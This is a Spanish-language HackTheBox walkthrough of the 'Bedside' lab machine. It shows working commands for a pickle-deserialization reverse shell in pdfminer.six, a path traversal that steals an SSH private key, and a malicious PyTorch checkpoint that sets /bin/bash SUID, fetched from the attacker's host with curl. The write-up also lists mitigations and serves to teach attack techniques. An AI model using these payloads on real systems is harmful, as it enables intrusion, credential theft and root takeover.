---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (Debian) + contenedor Docker
Dificultad: Medium
VectorInicial: Subida de PDF + deserialización insegura de CMap pickle en pdfminer.six (CVE-2025-64512)
ServicioInicial: Portal web research.bedside.htb (Apache + procesador pdfminer.six)
PuertoInicial: 80
Credenciales: developer / clave privada Ed25519 obtenida por path traversal en esm.sh/x
Usuarios: datawrangler (contenedor), developer (host), root
Privesc: Checkpoint PyTorch malicioso en /datastore compartido + trainer MONAI ejecutable mediante sudo
Tecnicas:
  - Enumeración de virtual hosts
  - subida de archivos
  - deserialización pickle
  - RCE
  - enumeración de contenedor
  - path traversal
  - lectura arbitraria de archivos
  - robo de clave SSH
  - abuso de volumen Docker compartido
  - checkpoint PyTorch malicioso
  - SUID
Herramientas: gomap, ffuf, curl, Python, pdfminer.six, SSH, PyTorch, MONAI
Fecha: 2026-10-22
---
<img width="277" alt="Bedside" src="img/bedside.png" />

# Bedside — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Linux Debian con worker de procesamiento en un contenedor Docker |
| Dificultad | Medium |
| IP asignada | `10.129.178.187` |
| Dominios | `bedside.htb`, `research.bedside.htb` |
| Servicio interno | `172.17.0.1:3000` — servidor de desarrollo `esm.sh/x` |
| Acceso inicial | RCE como `datawrangler` mediante CVE-2025-64512 |
| Usuario del host | `developer` mediante clave SSH obtenida por CVE-2025-59341 |
| USER flag | `[flag omitida]` (`/home/developer/user.txt`) |
| ROOT flag | `[flag omitida]` (`/root/root.txt`) |

## Resumen de la cadena

1. **Virtual host**: la enumeración descubre `research.bedside.htb` y su portal de subida.
2. **Foothold**: un PDF referencia un CMap `.pickle.gz` malicioso; `pdfminer.six` lo deserializa y entrega RCE como `datawrangler` dentro de Docker.
3. **Contenedor → host**: el contenedor alcanza `172.17.0.1:3000`; un path traversal en `esm.sh/x` permite leer la clave SSH de `developer`.
4. **User**: acceso SSH al host como `developer` y lectura de `/home/developer/user.txt`.
5. **Root**: el trainer permitido por sudo carga el checkpoint `.pt` más reciente desde `/datastore`, volumen escribible desde el contenedor. Un checkpoint PyTorch malicioso marca `/bin/bash` como SUID.
6. **Root flag**: `/bin/bash -p` conserva EUID 0 y permite leer `/root/root.txt`.

```text
Internet ──80──> Apache / research.bedside.htb
                      │ PDF + pickle (CVE-2025-64512)
                      ▼
               Docker: datawrangler
                      │ 172.17.0.1:3000
                      │ path traversal (CVE-2025-59341)
                      ▼
               SSH: developer@bedside
                      │ sudo bedside_trainer.py
                      │ /datastore compartido + checkpoint pickle
                      ▼
                    root
```

---

## 1. Enumeración

### GoMap

Se utilizó GoMap v2.5.0 (`c95e0cde3761463382192546b833ae44f3f17d01`):

```bash
gomap -s -p - 10.129.178.187 \
  --timeout 4000 --retries 3 --adaptive-timeout=false --details
```

Resultado:

```text
PORT  STATE  SERVICE  VERSION
22    open   ssh      SSH-2.0 - OpenSSH 10.0p2 Debian-7+deb13u4
80    open   http     Apache 2.4.68 (Debian)
```

GoMap dejó un único puerto sin resolver por timeout. El primer escaneo con los
valores predeterminados dejó 304; aumentar timeout y reintentos resolvió 303 de
ellos, por lo que el control de timeout/reintentos funcionó correctamente.

### Web y virtual hosts

La IP redirigía a `http://bedside.htb/`. Como no se podía modificar
`/etc/hosts`, se emplearon `--resolve` y la cabecera `Host`:

```bash
curl --resolve bedside.htb:80:10.129.178.187 http://bedside.htb/

ffuf -u http://10.129.178.187/ \
  -H 'Host: FUZZ.bedside.htb' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc 200
```

Se descubrió `research.bedside.htb`. El portal permitía subir imágenes, PDF y
archivos comprimidos. Las respuestas incluían:

```http
X-Powered-By: pdfminer.six
```

Los ficheros quedaban accesibles en `/uploads/`. Un error de validación reveló
la ruta absoluta del servidor:

```text
/var/www/research.bedside.htb/uploads
```

---

## 2. Foothold: pdfminer.six → RCE en Docker

### CVE-2025-64512

`pdfminer.six` cargaba CMaps mediante `pickle.loads()`. Un PDF podía controlar
el nombre del CMap y hacerlo apuntar a un `.pickle.gz` previamente subido. Al
deserializarlo se ejecutaba `__reduce__()`.

El generador, `exploit.py`, está publicado junto con el detalle del CVE en
[NexusFireMan/Exploits — CVE-2025-64512](https://github.com/NexusFireMan/Exploits/tree/main/CVE-2025-64512).

Uso:

```bash
python3 exploit.py --lhost 10.10.16.22 --lport 4444 --upload-dir /var/www/research.bedside.htb/uploads --output-dir ./out
nc -lvnp 4444

curl --resolve research.bedside.htb:80:10.129.178.187 \
  -F 'uploadFile=@out/cmap.pickle.gz' http://research.bedside.htb/

curl --resolve research.bedside.htb:80:10.129.178.187 \
  -F 'uploadFile=@out/poc.pdf' http://research.bedside.htb/
```

El worker tardaba aproximadamente 30-60 segundos en procesar el PDF. Se obtuvo
una shell en un contenedor Docker:

```text
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
hostname: data-wrangler
pwd: /app
```

La enumeración mostró `/datastore` montado desde `/dev/sda4` y compartido con
el host:

```text
/dev/sda4 on /datastore type ext4 (rw,...)
/dev/sda4 on /var/www/research.bedside.htb/uploads type ext4 (rw,...)
```

---

## 3. Contenedor → host: esm.sh/x → SSH como developer

### Servicio interno

Desde el contenedor era accesible un servicio filtrado externamente:

```bash
curl http://172.17.0.1:3000/
```

El HTML identificó el servidor de desarrollo:

```text
Built with esm.sh/x
```

### CVE-2025-59341: path traversal en esm.sh/x

Era necesario usar `curl --path-as-is` para que el cliente no normalizara los
segmentos `../`:

```bash
curl --path-as-is \
  'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

La respuesta procedía del host y reveló el usuario `developer`. Se leyó su
clave privada:

```bash
curl --path-as-is \
  'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1' \
  > id_rsa

chmod 600 id_rsa
ssh -i id_rsa developer@10.129.178.187
```

Ya en el host:

```bash
id
# uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)

cat ~/user.txt
# [flag omitida]
```

---

## 4. Escalada de privilegios: checkpoint PyTorch → root

### Sudo y trainer MONAI/PyTorch

```bash
sudo -l
```

```text
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

El trainer buscaba el checkpoint `.pt` más reciente en
`/datastore/checkpoints` y lo cargaba mediante `monai.handlers.CheckpointLoader`.
El formato de PyTorch utiliza pickle y `/datastore` era escribible como
`datawrangler` desde el contenedor.

Se generó el checkpoint en el host, donde PyTorch ya estaba instalado:

```python
import os
import torch

class Evil:
    def __reduce__(self):
        return (os.system, ("chmod u+s /bin/bash",))

torch.save({"model": Evil()}, "/tmp/latest.pt")
```

El script completo (`checkpoint_rce.py`), con el comando por defecto sustituido
por uno inocuo, está publicado junto al anterior en
[NexusFireMan/Exploits — CVE-2025-64512](https://github.com/NexusFireMan/Exploits/tree/main/CVE-2025-64512):

```bash
python3 checkpoint_rce.py -o latest.pt -c "chmod u+s /bin/bash"
```

Se transfirió `latest.pt` al equipo atacante y, desde el contenedor, al volumen
compartido:

```bash
curl http://10.10.16.22:8090/latest.pt \
  -o /datastore/checkpoints/zzzz_root.pt
```

Para que el trainer alcanzara el bloque de carga se dejó una imagen PNG válida
en `/datastore/processed/sample.png`. Después se ejecutó exactamente el comando
permitido por sudo:

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

La deserialización ejecutó el payload antes de que MONAI abortara al intentar
cargar el entero devuelto por `os.system` como `state_dict`:

```text
Found checkpoint /datastore/checkpoints/zzzz_root.pt, loading...
TypeError: Expected state_dict to be dict-like, got <class 'int'>.
```

El error era posterior a la ejecución del payload:

```bash
ls -l /bin/bash
# -rwsr-xr-x 1 root root ... /bin/bash

/bin/bash -p
id
# uid=1000(developer) gid=1000(developer) euid=0(root) ...

cat /root/root.txt
# [flag omitida]
```

---

## 5. Notas y mitigaciones

- Actualizar `pdfminer.six` y eliminar cualquier carga de pickle no confiable.
- Aislar los uploads del directorio de CMaps y procesarlos con mínimos permisos.
- Actualizar `esm.sh/x`; no exponer servidores de desarrollo y normalizar rutas.
- No compartir volúmenes escribibles entre procesos con distintos niveles de
  privilegio.
- Cargar checkpoints con formatos seguros y validarlos criptográficamente.
- Evitar ejecutar como root pipelines que consumen modelos controlables por
  usuarios de menor privilegio.
